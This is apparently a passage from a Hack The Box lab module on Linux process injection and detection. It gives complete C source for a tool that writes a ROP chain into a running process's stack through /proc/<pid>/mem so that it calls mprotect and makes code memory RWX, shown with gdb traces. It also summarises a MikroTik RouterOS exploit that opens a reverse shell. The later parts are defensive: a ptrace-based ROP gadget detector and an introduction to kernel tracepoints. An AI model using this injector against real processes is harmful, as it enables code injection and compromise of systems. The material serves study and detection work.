| `procfs_find_executable_region_end_address(pid_t pid)` | Similar to the start address function, scan `/proc/[pid]/maps` to find the first executable region excluding `libc` and return its end address, defining the bounds of the process's executable segment. |
| `procfs_get_stack_return_address(uintptr_t sp, pid_t pid, uintptr_t text_start, size_t text_size)` | Open `/proc/[pid]/mem` and scan the stack memory starting from `sp`, reading sequential values to find one that falls inside the executable code segment, identifying a return address saved on the stack. |
| `get_proc_libc_base(pid_t pid)` | Parse `/proc/[pid]/maps` line by line to locate the memory mapping of the loaded `libc` library, returning its base address for use in function resolution or memory analysis. |

The function stops the target process with `SIGSTOP`, reads its current stack pointer from `/proc/<pid>/syscall`, and identifies the process’s `.text` section from `/proc/<pid>/maps` as the main executable code region. It then scans the stack starting at the stack pointer for a value pointing into this `.text` section, treating it as a `saved return address` where a ROP chain can be `safely injected`. If any step fails, the process is resumed with `SIGCONT` to avoid leaving it stopped. The ROP chain is written into the call stack using the `memwrite` function, which simply writes directly to `/proc/<pid>/mem`.

```c
int stack_overwrite_rop(pid_t pid, uintptr_t address, uintptr_t libc_base) {
  
    // Step 1: Stop the process execution by sending a SIGSTOP signal
    if (kill(pid, SIGSTOP) != 0) {
        perror("kill SIGSTOP");
        return -1;
    }

    // Step 2: Identify the stack pointer (RSP) of the process by parsing the procfs syscall file
    long stack_pointer = procfs_get_stack_pointer(pid);
    if (!stack_pointer) {
        kill(pid, SIGCONT);
        return -1;
    }

    // Step 3: Get process text section (.text) range from maps file
    long text_section_start = procfs_find_executable_region_start_address(pid);
    if (!text_section_start) {
        kill(pid, SIGCONT);
        return -1;
    }
    long text_section_end = procfs_find_executable_region_end_address(pid);
    if (!text_section_end) {
        kill(pid, SIGCONT);
        return -1;
    }
    long text_section_size = text_section_end - text_section_start;

    // Step 4: Identify a valid return address on the stack
    long stack_ret_address = procfs_get_stack_return_address(stack_pointer, pid, text_section_start, text_section_size);
    if (!stack_ret_address) {
        kill(pid, SIGCONT);
        return -1;
    }
  
    // Step 5: Construct a ROP chain to call mprotect and mark the memory region (starting at "address") executable
    long pop_rdi     = libc_base + POP_RDI_RET;
    long pop_rsi     = libc_base + POP_RSI_RET;
    long pop_rax     = libc_base + POP_RAX_RET;
    long pop_rdx_r12 = libc_base + POP_RDX_R12_RET;   
    long syscall_gadget = libc_base + SYSCALL_RET;
    long mprotect_syscall_num = 10; // Syscall number for mprotect
    long region_size = 0x1000;      // Size of region to make executable
    long prot_rwx    = 7;           // RWX permissions
    long junk        = 0xdeadbeef;           // For unused register (R12)
    
    // ROP chain construction & writing via /proc/<pid>/mem

    // POP RDI + address (first argument: address to modify)
    memwrite(pid, (void *)stack_ret_address, &pop_rdi, sizeof(long));
    stack_ret_address += sizeof(long);
    memwrite(pid, (void *)stack_ret_address, &address, sizeof(long));
    stack_ret_address += sizeof(long);

    // POP RSI + region_size (second argument: size of region)
    memwrite(pid, (void *)stack_ret_address, &pop_rsi, sizeof(long));
    stack_ret_address += sizeof(long);
    memwrite(pid, (void *)stack_ret_address, &region_size, sizeof(long));
    stack_ret_address += sizeof(long);

    // POP RDX + prot_rwx (third argument: permissions mask) + junk for R12
    memwrite(pid, (void *)stack_ret_address, &pop_rdx_r12, sizeof(long));
    stack_ret_address += sizeof(long);
    memwrite(pid, (void *)stack_ret_address, &prot_rwx, sizeof(long));  // goes to RDX
    stack_ret_address += sizeof(long);
    memwrite(pid, (void *)stack_ret_address, &junk, sizeof(long));      // goes to R12 (ignored)
    stack_ret_address += sizeof(long);

    // POP RAX + mprotect_syscall_num (set RAX to mprotect syscall number)
    memwrite(pid, (void *)stack_ret_address, &pop_rax, sizeof(long));
    stack_ret_address += sizeof(long);
    memwrite(pid, (void *)stack_ret_address, &mprotect_syscall_num, sizeof(long));
    stack_ret_address += sizeof(long);

    // SYSCALL (perform mprotect syscall)
    memwrite(pid, (void *)stack_ret_address, &syscall_gadget, sizeof(long));
    stack_ret_address += sizeof(long);

    // Step 7: Resume process execution by sending a SIGCONT signal
    if (kill(pid, SIGCONT) != 0) {
        perror("kill SIGCONT");
        return -1;
    }

    return 0;
}
```

In the `main` function, the injector first retrieves the base address of libc, which is needed to compute the actual addresses of the gadgets. It also obtains a memory address that is readable and executable (`r-xp`) from `/proc/<pid>/maps`; this is the address whose protection will be changed by `mprotect` to assign it RWX permissions (`rwxp`).

```c
int main(int argc, char *argv[]) {
    if (argc != 2) {
        fprintf(stderr, "Usage: %s <pid>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);

    // Get libc base address
    uintptr_t libc_base = get_proc_libc_base(pid);
    if (!libc_base) {
        fprintf(stderr, "Failed to retrieve libc base address\n");
        return 1;
    }
    printf("Libc base address: 0x%lx\n", libc_base);

    // Find an executable memory address
    uintptr_t exec_addr = find_executable_address(pid);
    if (!exec_addr) {
        fprintf(stderr, "Failed to find executable address\n");
        return 1;
    }
    printf("Executable address : 0x%lx\n", exec_addr);

    // Call the ROP chain function
    int result = stack_overwrite_rop(pid, exec_addr, libc_base);
    if (result != 0) {
        fprintf(stderr, "Failed to execute ROP chain\n");
        return 1;
    }

    printf("ROP chain injected successfully\n");
    return 0;
}
```

The injector can be compiled with `gcc` as follows:

```shell
lab_adm@ubuntu:~/htb/rop$ gcc ./rop_exec.c -o rop_exec
```

### Injecting and Observing the ROP Chain

We will use `gdb` to analyze the execution of the ROP chain. First, we launch a process such as `/bin/ping` under the debugger, as this will be the target process.

```shell
lab_adm@ubuntu:~/htb/rop$ gdb -q /bin/ping

Reading symbols from /bin/ping...
(No debugging symbols found in /bin/ping)
(gdb) 
```

Next, we run the process to perform a dummy task, such as pinging localhost:

```shell
(gdb) r localhost

Starting program: /usr/bin/ping localhost
PING localhost (127.0.0.1) 56(84) bytes of data.
64 bytes from localhost (127.0.0.1): icmp_seq=1 ttl=64 time=0.028 ms
64 bytes from localhost (127.0.0.1): icmp_seq=2 ttl=64 time=0.028 ms
```

Once the program is running, we use our exploit to inject the ROP chain into it. Since we are using `ptrace` on a remote process, make sure to run the program with root privileges.

```shell
lab_adm@ubuntu:~/htb/rop$ sudo ./rop_exec $(pidof ping)

Libc base address: 0x7fcb282a6000
Executable address : 0x55cd559da000
ROP chain injected successfully
```

On the gdb side, the `ping` process is immediately stopped after receiving the `SIGSTOP` signal. This is an opportunity to examine the top of the call stack by inspecting memory starting from `RSP`:

```shell
64 bytes from localhost (127.0.0.1): icmp_seq=231 ttl=64 time=0.055 ms
64 bytes from localhost (127.0.0.1): icmp_seq=232 ttl=64 time=0.033 ms

Program received signal SIGSTOP, Stopped (signal).
0x00007fcb283c66a7 in __libc_recvmsg (fd=3, msg=0x7ffe56d73750, flags=0) at ../sysdeps/unix/sysv/linux/recvmsg.c:28
28      in ../sysdeps/unix/sysv/linux/recvmsg.c
 
(gdb) x/10gx $rsp

0x7ffe56d736e8: 0x00007fcb282c9b6a      0x000055cd559da000
0x7ffe56d736f8: 0x00007fcb282cc01f      0x0000000000001000
0x7ffe56d73708: 0x00007fcb283bf431      0x0000000000000007
0x7ffe56d73718: 0x00000000deadbeef      0x00007fcb282dc174
0x7ffe56d73728: 0x000000000000000a      0x00007fcb283090a9
```

The ROP chain has been successfully written into the call stack of the target process. This can be verified by disassembling each of the instruction addresses.

```shell
(gdb) set disassembly-flavor intel

(gdb) x/2i 0x00007fcb282c9b6a
   0x7fcb282c9b6a <init_cacheinfo+234>: pop    rdi
   0x7fcb282c9b6b <init_cacheinfo+235>: ret  
   
(gdb) x/2i 0x00007fcb282cc01f
   0x7fcb282cc01f <__gconv_close_transform+239>:        pop    rsi
   0x7fcb282cc020 <__gconv_close_transform+240>:        ret    

   
(gdb) x/3i 0x00007fcb283bf431
   0x7fcb283bf431 <__qgcvt+49>: pop    rdx
   0x7fcb283bf432 <__qgcvt+50>: pop    r12
   0x7fcb283bf434 <__qgcvt+52>: ret  
```

We can also identify the `mprotect` arguments written on the stack, including the address that will have its protection changed, which in this case is `0x000055cd559da000`.

Let's check `/proc/<pid>/maps` to see the protection currently assigned to the region containing this address.

```shell
lab_adm@ubuntu:~/htb/rop$ addr=0x000055cd559da000; pid=$(pidof ping); awk -v a="$addr" 'BEGIN{a_num=strtonum(a)} {split($1,r,"-"); start=strtonum("0x" r[1]); end=strtonum("0x" r[2]); if(a_num>=start && a_num<end) print $0}' /proc/$pid/maps

55cd559d9000-55cd559e3000 r-xp 00003000 fd:00 9093                       /usr/bin/ping
```

This address is located within the region starting at `0x55cd559d9000` and ending at `0x55cd559e3000`, which has `r-xp` protection, as expected.

Next, in `gdb`, to gradually trace the execution of the ROP chain and confirm whether it is correctly executed and the memory region’s protection is changed, we resume the `ping` process until it reaches the first gadget (`pop rdi; ret`) located at `0x00007fcb282c9b6a`.

```shell
(gdb) c
Continuing.

Program received signal SIGCONT, Continued.
0x00007fc2ab0de6a7 in __libc_recvmsg (fd=3, msg=0x7ffc88c0a9a0, flags=0) at ../sysdeps/unix/sysv/linux/recvmsg.c:28
28      in ../sysdeps/unix/sysv/linux/recvmsg.c


(gdb) until *0x00007fcb282c9b6a
0x00007fcb282c9b6a in init_cacheinfo () at ../sysdeps/x86/cacheinfo.c:791
791     ../sysdeps/x86/cacheinfo.c: No such file or directory.
```

Then, we can step through the execution using `si` until we reach the `syscall; ret` gadget.

```shell
(gdb) x/i $pc
=> 0x7fcb282c9b6a <init_cacheinfo+234>: pop    rdi

(gdb) si
0x00007fcb282c9b6b      791     in ../sysdeps/x86/cacheinfo.c

(gdb) x/i $pc
=> 0x7fcb282c9b6b <init_cacheinfo+235>: ret  

<SNIP>

(gdb) x/i $pc
=> 0x7fcb283090a9 <__funlockfile+73>:   syscall
```

We verify that the `RDI`, `RSI`, `RDX`, and `RAX` registers contain the correct values before triggering the `syscall`.

```shell
(gdb) print /x $rdi
$1 = 0x55cd559da000

(gdb) print /x $rsi
$2 = 0x1000

(gdb) print /x $rdx
$3 = 0x7

(gdb) print /x $rax
$4 = 0xa 

(gdb) si
0x00007fc2ab0210ab      27      in ../sysdeps/pthread/funlockfile.c

(gdb) x/i $pc
=> 0x7fcb283090aa <__funlockfile+75>:   ret 
```

The syscall has now been executed. We can re-check the status of the region containing the target address `0x000055cd559da000`.

```shell
lab_adm@ubuntu:~/htb/rop$ addr=0x000055cd559da000; pid=$(pidof ping); awk -v a="$addr" 'BEGIN{a_num=strtonum(a)} {split($1,r,"-"); start=strtonum("0x" 
r[1]); end=strtonum("0x" r[2]); if(a_num>=start && a_num<end) print $0}' /proc/$pid/maps

55cd559d9000-55cd559e3000 rwxp 00004000 fd:00 9093                       /usr/bin/ping
```

The protection of the region has successfully changed from `r-wp` to `rwxp`, thanks to the arbitrary `mprotect` call triggered using the ROP chain.

So far, we have executed the most `minimal` and `straightforward` ROP chain exploit, simulated without accounting for ASLR or for resuming program execution. This example is nonetheless sufficient to demonstrate the effectiveness of this `injection`/`exploitation` method for the arbitrary triggering of system calls, and it prepares us to show how to analyze the call stack after a system call invocation to search for ROP gadgets.

[This VulnCheck article](https://www.vulncheck.com/blog/mikrotik-foisted-revisited) explains how attackers exploit a security flaw ([CVE-2023-30799](https://nvd.nist.gov/vuln/detail/cve-2023-30799)) in MikroTik RouterOS on Linux-based routers using a ROP chain to gain full control (root access) and set up a hidden connection back to themselves. After logging in with default "admin" credentials (often left blank or easily guessed), attackers upload a malicious file (a "stage2" shared object with self-running code) and a tool called BusyBox to the router's storage via its web interface, avoiding less secure methods like FTP. The exploit uses a ROP chain, small pieces of existing code in the router's `/nova/bin/www` program, to trick the system: one piece repositions the stack (like a pointer for data) to the attacker's data, another loads the malicious file's name into a register, and a final piece runs `dlopen` to load the file, which automatically triggers code to make busybox executable and open a secret "reverse shell" connection to the attacker's computer for full control.


# ROP Gadgets Detection with Ptrace
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **rop_detect.c**: `/home/lab_adm/htb/rop/rop_detect.c`
- **rop_detect**: `/home/lab_adm/htb/rop/rop_detect`

---

In the previous section, we analyzed in detail how to simulate the injection of a ROP chain and how it is executed. In the example we studied, we inspected the state of the ROP chain using gdb by examining the stack contents, starting from the top at `RSP`.

We previously examined how `ptrace` can trace system calls in a remote process. In this section, we will automate the stack inspection when a sensitive system call, such as `mprotect`, is triggered and search for potential gadgets on the call stack at that precise point.

On x86_64 Linux, a `ret` pops a 64-bit return address and advances `RSP` by 8 bytes, so `RSP` moves by 8 bytes for each gadget return. The diagram below shows the values of `RSP` and other relevant registers before and after the execution of the ROP chain.

![Two side-by-side stacks titled “Before” and “After ROP Chain Execution.” Each shows a ROP chain that sets Linux syscall registers via gadgets: pop rdi; ret → 0x55c067440f40, pop rsi; ret → 0x1000, pop rdx; pop r12; ret → 0x7 then 0xdeadbeef (junk), pop rax; ret → 0x10, then syscall; ret. After execution, registers hold: RDI=0x55c067440f40, RSI=0x1000, RDX=0x7, R12=0xdeadbeef, RAX=0x10. RSP arrows shown on both stacks.](images/module-316-009.png)

Thus, our approach will be to monitor the `mprotect` syscall in the `ping` process and, if it is invoked, walk the stack `backwards` from `RSP` to collect the return addresses that led to the syscall. For each candidate address, we will disassemble the initial opcodes and print the resulting assembly to identify potential ROP gadgets. We use the [Capstone](https://www.capstone-engine.org/) Framework to translate opcodes into human-readable instructions.

Let's walk through it step by step. The complete code is in `/home/lab_adm/htb/rop/rop_detect.c`.

First, we include the required headers, notably the Capstone header `capstone.h`. The dependency is already installed on the machine, so no additional setup is required.

```c
#include <sys/ptrace.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <sys/reg.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <errno.h>
#include <capstone/capstone.h>

#define SYS_mprotect 10.        // mprotect syscall id
#define MAX_STACK_FRAMES 10     // Maximum stack frames to analyze
#define MAX_OPCODES 32          // Maximum number of bytes to decode
```

`rop_detect.c` also uses two utility functions for reading memory. We can find the descriptions of the functions in the table below.


| Function      | Description                                                                 |
|---------------|-------------------------------------------------------------------------|
| `read_memory` | Reads one machine word from another process’s memory at a given address |
| `read_bytes`  | Reads multiple bytes from another process’s memory into a local buffer  |

The `decode_and_print_opcodes` function uses Capstone functions to decode and print a block of x86-64 machine code and its instructions up to the first `ret` that is encountered. 

```c
void decode_and_print_opcodes(unsigned char *code, size_t size, unsigned long addr) {
    csh handle;
    cs_insn *insn;
    size_t count;

    if (cs_open(CS_ARCH_X86, CS_MODE_64, &handle) != CS_ERR_OK) 
        return;

    count = cs_disasm(handle, code, size, addr, 0, &insn);
    if (count > 0) {
        size_t last_ret = count;
        for (size_t i = 0; i < count; i++) {
            if (strcmp(insn[i].mnemonic, "ret") == 0) {
                last_ret = i;
                break;
            }
        }

        // Print only if a 'ret' instruction was found.
        if (last_ret < count) {
            for (size_t i = 0; i <= last_ret; i++) {
                printf(" %s", insn[i].mnemonic);
                if (insn[i].op_str[0] != '\0')
                    printf(" %s", insn[i].op_str);
            }
        }
    }

    cs_free(insn, count);
    cs_close(&handle);
}
```

[cs_open](https://d-capstone.dpldocs.info/capstone.capstone.cs_open.html) initializes a Capstone handle. [cs_disasm](https://d-capstone.dpldocs.info/capstone.capstone.cs_disasm.html) disassembles the code buffer, producing an array of [cs_insn](https://d-capstone.dpldocs.info/capstone.capstone.cs_insn.html) structures, each representing a `single instruction` with its `mnemonic`, `operand`, and `address`. The function then iterates over these instructions to locate the first `ret` instruction.

The `print_stack_trace` function shown below prints a simple stack trace for a target process by walking the stack using the `RSP` register from a given `user_regs_struct` that will later be retrieved using `ptrace`. For each stack frame up to `MAX_STACK_FRAMES`, it calculates the address of the saved return pointer and uses `read_memory` to read the pointer value from the target process's memory. If the memory is readable, it then uses `read_bytes` to fetch the machine code at that address and calls `decode_and_print_opcodes` to disassemble and print the instructions in a human-readable format up to the first `ret`.

```c
void print_stack_trace(pid_t pid, struct user_regs_struct *regs) {
    printf("Stack trace for mprotect call (using rsp):\n");
    unsigned long rsp = regs->rsp;

    for (int i = 0; i < MAX_STACK_FRAMES; i++) {
        unsigned long stack_addr = rsp - (i + 1) * 8;
        long frame_addr = read_memory(pid, stack_addr);
        if (frame_addr == -1) {
            printf("  Frame %d: [unreadable] stack 0x%lx\n", i, stack_addr);
            continue;
        }

        printf("  Frame %d: stack 0x%lx -> 0x%lx = ", i, stack_addr, frame_addr);

        unsigned char opcodes[MAX_OPCODES];
        int bytes_read = read_bytes(pid, frame_addr, opcodes, MAX_OPCODES);

        if (bytes_read > 0)
            decode_and_print_opcodes(opcodes, bytes_read, frame_addr);

        printf("\n");
    }
}
```

The `main` function attaches to a target process using `ptrace` and monitors its system calls. It waits for each syscall stop, checks if it is `mprotect` by checking if the syscall ID (contained in `RAX`) corresponds to that of `mprotect`, and if so, prints its arguments and calls `print_stack_trace` to display the instructions at each stack frame. The loop continues until the process exit, after which it detaches from the process.

```c
int main(int argc, char *argv[]) {
    if (argc != 2) {
        fprintf(stderr, "Usage: %s <pid>\n", argv[0]);
        exit(1);
    }

    pid_t child = atoi(argv[1]);

    if (ptrace(PTRACE_ATTACH, child, NULL, NULL) == -1) {
        perror("ptrace attach");
        exit(1);
    }

    printf("Attached to process %d\n", child);

    int status;
    waitpid(child, &status, 0);

    if (ptrace(PTRACE_SETOPTIONS, child, 0, PTRACE_O_TRACESYSGOOD) == -1) {
        perror("ptrace setoptions");
        exit(1);
    }

    while (1) {
        if (ptrace(PTRACE_SYSCALL, child, NULL, NULL) == -1) break;
        waitpid(child, &status, 0);
        if (WIFEXITED(status)) break;

        struct user_regs_struct regs;
        if (ptrace(PTRACE_GETREGS, child, NULL, &regs) == -1) break;

        if (regs.orig_rax == SYS_mprotect) {
            printf("mprotect called: start=0x%llx, len=%llu, prot=0x%llx\n",
                   regs.rdi, regs.rsi, regs.rdx);
            print_stack_trace(child, &regs);
        }

        if (ptrace(PTRACE_SYSCALL, child, NULL, NULL) == -1) break;
        waitpid(child, &status, 0);
        if (WIFEXITED(status)) break;
    }

    if (ptrace(PTRACE_DETACH, child, NULL, NULL) == -1) perror("ptrace detach");
    return 0;
}
```

`rop_detect.c` can be easily compiled with `gcc` as follows. Note that we must link the Capstone library during compilation.

```shell
lab_adm@ubuntu:~/htb/rop$ gcc ./rop_detect.c -o ./rop_detect -lcapstone
```

Now that the detection proof-of-concept is ready, we can launch a `ping` process:

```shell
lab_adm@ubuntu:~/htb/ptrace$ ping localhost

PING localhost (127.0.0.1) 56(84) bytes of data.
64 bytes from localhost (127.0.0.1): icmp_seq=1 ttl=64 time=0.021 ms
64 bytes from localhost (127.0.0.1): icmp_seq=2 ttl=64 time=0.038 ms
64 bytes from localhost (127.0.0.1): icmp_seq=3 ttl=64 time=0.031 ms
64 bytes from localhost (127.0.0.1): icmp_seq=4 ttl=64 time=0.050 ms
```

Next, we attach `rop_detect` to the `ping` process. The `mprotect` system calls of the `ping` process are now being monitored.

```shell
lab_adm@ubuntu:~/htb/ptrace$ sudo ./rop_detect $(pidof ping)
[sudo] password for lab_adm: 

Attached to process 939822
```

Next, we simulate the injection of a ROP chain into the `ping` process using `rop_exec`:

```shell
lab_adm@ubuntu:~/htb/ptrace$ sudo ./rop_exec $(pidof ping)
[sudo] password for lab_adm: 

Libc base address: 0x7f6e918b2000
Executable address: 0x56311a57b000
ROP chain injected successfully
```

`rop_detect` immediately detects a call to the `mprotect` system call and analyzes the instructions at the addresses preceding it on the call stack, effectively revealing the `presence of ROP gadgets` as well as the values they seek to manipulate or place onto registers:

```shell
lab_adm@ubuntu:~/htb/rop$ sudo ./rop_detect $(pidof ping)

Attached to process 939822
mprotect called: start=0x56311a57b000, len=4096, prot=0x7
Stack trace for mprotect call (using rsp):
  Frame 0: stack 0x7fff7ea12950 -> addr 0x7f6e919150a9 | opcodes: syscall ret
  Frame 1: stack 0x7fff7ea12948 -> addr 0xa | opcodes:
  Frame 2: stack 0x7fff7ea12940 -> addr 0x7f6e918e8174 | opcodes: pop rax ret
  Frame 3: stack 0x7fff7ea12938 -> addr 0xdeadbeef | opcodes:
  Frame 4: stack 0x7fff7ea12930 -> addr 0x7 | opcodes:
  Frame 5: stack 0x7fff7ea12928 -> addr 0x7f6e919cb431 | opcodes: pop rdx pop r12 ret
  Frame 6: stack 0x7fff7ea12920 -> addr 0x1000 | opcodes:
  Frame 7: stack 0x7fff7ea12918 -> addr 0x7f6e918d801f | opcodes: pop rsi ret
  Frame 8: stack 0x7fff7ea12910 -> addr 0x56311a57b000 | opcodes:
  Frame 9: stack 0x7fff7ea12908 -> addr 0x7f6e918d5b6a | opcodes: pop rdi ret
```

A broader application of this mechanism could involve combining it with eBPF or another telemetry system that enables inspection of the call stack.


# Kernel Tracepoints & Yara
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **ScInject**: `/home/lab_adm/htb/tracepoints/ScInject`
- **refinject**: `/home/lab_adm/htb/challenges/refinject`
- **tracepoint_mem_dump.sh**: `/home/lab_adm/htb/tracepoints/tracepoint_mem_dump.sh`
---

## Working with Kernel Tracepoints

[Kernel tracepoints](https://www.kernel.org/doc/html/v4.14/core-api/tracepoint.html) are predefined instrumentation points compiled into the Linux kernel and located at relevant locations within it that expose `structured`, `type-safe` hooks into kernel execution so userspace and kernel-level tooling can observe `runtime` activity with very low overhead and without the need to recompile the kernel. Their purpose is to provide `precise`, `filterable` visibility into kernel events across subsystems, such as `syscalls`, `scheduling`, `memory management`, `file systems`, `networking`, and many other aspects. Due to their low-level nature, tracepoints provide a very reliable interface for `security` and `system behavior` monitoring, especially when it comes to detection engineering, dynamic analysis, and TTPs hunting.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note: <code>Kernel tracepoints</code> differ from <a href="https://lwn.net/Articles/132196/">kprobes</a> in that they are <code>statically compiled</code> into the kernel at strategic locations, whereas kprobes are dynamic instrumentation hooks inserted at arbitrary instruction addresses at runtime. Unlike kprobes, tracepoints require no kernel modification or patching to be usable.</p>
    </div>
</div>

Each kernel tracepoint event is presented as a filesystem mounted at `/sys/kernel/debug/tracing` or `/sys/kernel/tracing`. Each tracepoint appears under its subsystem directory as an `event`:

```shell
lab_adm@ubuntu:~/htb$ sudo ls /sys/kernel/debug/tracing/events

alarmtimer    exceptions    initcall     msr             regmap      task
block         ext4          intel_iommu  napi            regulator   tcp
bpf_test_run  fib           iocost       neigh           resctrl     thermal
bridge        fib6          iommu        net             rpm         thermal_power_allocator
btrfs         filelock      irq          nmi             rseq        timer
cgroup        filemap       irq_matrix   oom             rtc         tlb
clk           fs            irq_vectors  page_isolation  sched       udp
cma           fs_dax        jbd2         pagemap         scsi        vmscan
compaction    ftrace        kmem         page_pool       signal      vsyscall
cpuhp         gpio          libata       percpu          skb         wbt
cros_ec       header_event  mce          power           smbus       workqueue
devfreq       header_page   mdio         printk          sock        writeback
devlink       huge_memory   migrate      qdisc           spi         x86_fpu
dma_fence     hwmon         mmc          ras             swiotlb     xdp
drm           hyperv        module       raw_syscalls    sync_trace  xen
enable        i2c           mpx          rcu             syscalls    xhci-hcd
```

The following table provides a description of some of the relevant events found here:

| Event Group / Subsystem          | Purpose and Data Exposed                                                                                             |
| -------------------------------- | -------------------------------------------------------------------------------------------------------------------- |
| `syscalls`                       | Tracks system call entry and exit. Exposes syscall number, arguments, return values, PIDs, and timestamps.           |
| `raw_syscalls`                   | Captures low-level syscall entry/exit before any wrappers. Exposes syscall number, arguments, and raw return values. |
| `sched`                          | Monitors process scheduling events. Exposes PID/TGID, CPU, run queue info, and context switch timestamps.            |
| `kmem`                           | Tracks kernel memory allocation/free events. Exposes allocation size, address, caller stack, and flags.              |
| `filemap` / `fs`                 | Observes file operations. Exposes inode numbers, file descriptors, offsets, and operation type (read, write, open).  |
| `net` / `sock`                   | Tracks networking events. Exposes socket descriptors, IP/port, protocol, and packet size.                            |
| `cgroup`                         | Monitors control group events. Exposes cgroup ID, task PID, and applied resource limits.                             |
| `workqueue`                      | Tracks deferred work execution. Exposes workqueue name, task PID, and queue timestamps.                              |
| `module`                         | Monitors module load/unload. Exposes module name, base address, and size.                                            |
| `oom`                            | Detects out-of-memory events. Exposes PID of killed task, memory usage stats, and cgroup info.                       |
| `signal`                         | Observes signal delivery. Exposes sending PID, receiving PID, and signal number.                                     |
| `ftrace` / `bpf`                 | Provides hooks for function tracing and BPF programs. Exposes function entry/exit, arguments, and timing info.       |
| `power` / `alarmtimer` / `timer` | Tracks timers, alarms, and power management events. Exposes timer IDs, expiration timestamps, and wakeup sources.    |
| `printk`                         | Monitors kernel log messages. Exposes message content, log level, PID, and timestamp.                                |
| `mce` / `ras`                    | Tracks hardware faults. Exposes error type, CPU, register values, and severity.                                      |
| `iommu` / `intel_iommu`          | Observes device memory mappings. Exposes DMA addresses, device IDs, and mapping/unmapping events.                    |


For instance, we can list the contents of the `printk` event directory as follows. The files `console`, `enable`, and `filter` are used to control [printk](https://docs.kernel.org/core-api/printk-basics.html) kernel messages.

```shell
lab_adm@ubuntu:~/htb$ sudo ls /sys/kernel/debug/tracing/events/printk/

console  enable  filter
```

The `enable` file is included under all event directories and controls the activation of the event tracing state. Writing `1` to it enables tracing, while `0` disables it. The `filter` file allows setting specific conditions to trace only certain `printk` messages, while `console` decides whether tracing messages should be redirected to the console or not (i.e., if `console` is set to `0`, `printk` messages won't appear in `dmesg` but will still be recorded).

The `/sys/kernel/debug/tracing/events/syscalls/` event directory contains tracepoints associated with system calls. We first notice the presence of three global control files: `enable`, `sys_exit_munlockall`, and `filter`. The `enable` file controls whether all the tracepoints in this directory should be active or not, and `filter` is a directory-wide filter whose conditions apply to all events under the directory and thus to all of the system call tracepoints.

We also observe multiple event directories prefixed with `sys_enter` or `sys_exit`. Each system call has two of these event directories: those prefixed with `sys_enter` trace the `entry` into the system call, while those prefixed with `sys_exit` monitor the `exit` from the system call. Thus, if we want to be notified when a system call is invoked, before it executes, we need to leverage the `sys_enter` tracepoint of the syscall. 

```shell
lab_adm@ubuntu:~/htb$ sudo ls /sys/kernel/debug/tracing/events/syscalls/

enable                       sys_enter_msync                   sys_exit_accept             sys_exit_munlockall
filter                       sys_enter_munlock                 sys_exit_accept4            sys_exit_munmap
sys_enter_accept             sys_enter_munlockall              sys_exit_access             sys_exit_name_to_handle_at
sys_enter_accept4            sys_enter_munmap                  sys_exit_acct               sys_exit_nanosleep
sys_enter_access             sys_enter_name_to_handle_at       sys_exit_add_key            sys_exit_newfstat
sys_enter_acct               sys_enter_nanosleep               sys_exit_adjtimex           sys_exit_newfstatat
sys_enter_add_key            sys_enter_newfstat                sys_exit_alarm              sys_exit_newlstat
sys_enter_adjtimex           sys_enter_newfstatat              sys_exit_arch_prctl         sys_exit_newstat
sys_enter_alarm              sys_enter_newlstat                sys_exit_bind               sys_exit_newuname
sys_enter_arch_prctl         sys_enter_newstat                 sys_exit_bpf                sys_exit_open
sys_enter_bind               sys_enter_newuname                sys_exit_brk                sys_exit_openat

<SNIP>
```

Each system call event directory, whether prefixed with `sys_enter` or `sys_exit`, contains several control files. In addition to `enable` and `filter`, there are also `format`, `hist`, `id`, and `trigger` files.

```shell
lab_adm@ubuntu:~/htb$ sudo ls /sys/kernel/debug/tracing/events/syscalls/sys_enter_memfd_create/

enable  filter  format  hist  id  trigger
```

```shell
lab_adm@ubuntu:~/htb$ sudo ls /sys/kernel/debug/tracing/events/syscalls/sys_exit_clone/

enable  filter  format  hist  id  trigger
```

```shell
lab_adm@ubuntu:~/htb$ sudo ls /sys/kernel/debug/tracing/events/syscalls/sys_enter_write/

enable  filter  format  hist  id  trigger
```

The `format` file describes the structure/format of the data that is collected by a specific tracepoint it lists. Let's examine the format of the data collected by the tracepoint for the `write` system call entry, i.e., `sys_enter_write`, which, if enabled, triggers at the time when `write` (Syscall ID `1`) is invoked.

```shell
lab_adm@ubuntu:~/htb$ sudo cat /sys/kernel/debug/tracing/events/syscalls/sys_enter_write/format

name: sys_enter_write
ID: 682
format:
        field:unsigned short common_type;       offset:0;       size:2; signed:0;
        field:unsigned char common_flags;       offset:2;       size:1; signed:0;
        field:unsigned char common_preempt_count;       offset:3;       size:1; signed:0;
        field:int common_pid;   offset:4;       size:4; signed:1;

        field:int __syscall_nr; offset:8;       size:4; signed:1;
        field:unsigned int fd;  offset:16;      size:8; signed:0;
        field:const char * buf; offset:24;      size:8; signed:0;
        field:size_t count;     offset:32;      size:8; signed:0;

print fmt: "fd: 0x%08lx, buf: 0x%08lx, count: 0x%08lx", ((unsigned long)(REC->fd)), ((unsigned long)(REC->buf)), ((unsigned long)(REC->count))
```

The following markdown table explains the meaning of all the data fields found in this data format description. It notably includes the three arguments `fd`, `buf`, and `count` from the system call prototype:

```c
ssize_t write(int fd, const void *buf, size_t count);
```

| Field                  | Type             | Description                                                                                       |
| ---------------------- | ---------------- | ------------------------------------------------------------------------------------------------- |
| `common_type`          | `unsigned short` | Internal kernel bookkeeping field identifying the trace event type.                               |
| `common_flags`         | `unsigned char`  | Kernel bookkeeping flags for the event.                                                           |
| `common_preempt_count` | `unsigned char`  | Tracks kernel preemption count at the time of the event.                                          |
| `common_pid`           | `int`            | PID of the process making the syscall.                                                            |
